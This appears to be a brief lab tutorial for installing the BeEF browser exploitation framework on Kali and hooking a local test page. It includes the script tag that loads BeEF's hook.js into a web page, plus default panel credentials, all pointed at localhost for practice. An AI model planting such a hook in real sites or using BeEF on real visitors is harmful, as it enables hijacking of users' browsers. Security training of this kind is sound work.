<d>BeEF XSS Installation & Setup</d>

<d>Step 1: Install BeEF</d>
<d>sudo apt install beef-xss</d>

<d>Step 2: Create a test website</d>
<d>cd /var/www/html/</d>
<d>mousepad index.html</d>
<d>Include &lt;script src="http://127.0.0.1:3000/hook.js"&gt;&lt;/script&gt;</d>

<d>Step 3: Run BeEF and Apache</d>
<d>sudo beef-xss</d>
<d>sudo service apache2 start</d>
<d>sudo service apache2 status</d>
<d>sudo service apache2 stop</d>

<d>Step 4: Test hooked browser</d>
<d>Open http://127.0.0.1/index.html</d>
<d>Login to BeEF dashboard at http://127.0.0.1:3000/ui/panel</d>
<d>Username: beef</d>
<d>Password: kali</d>
<d>Verify the hooked browser and try simple commands</d>
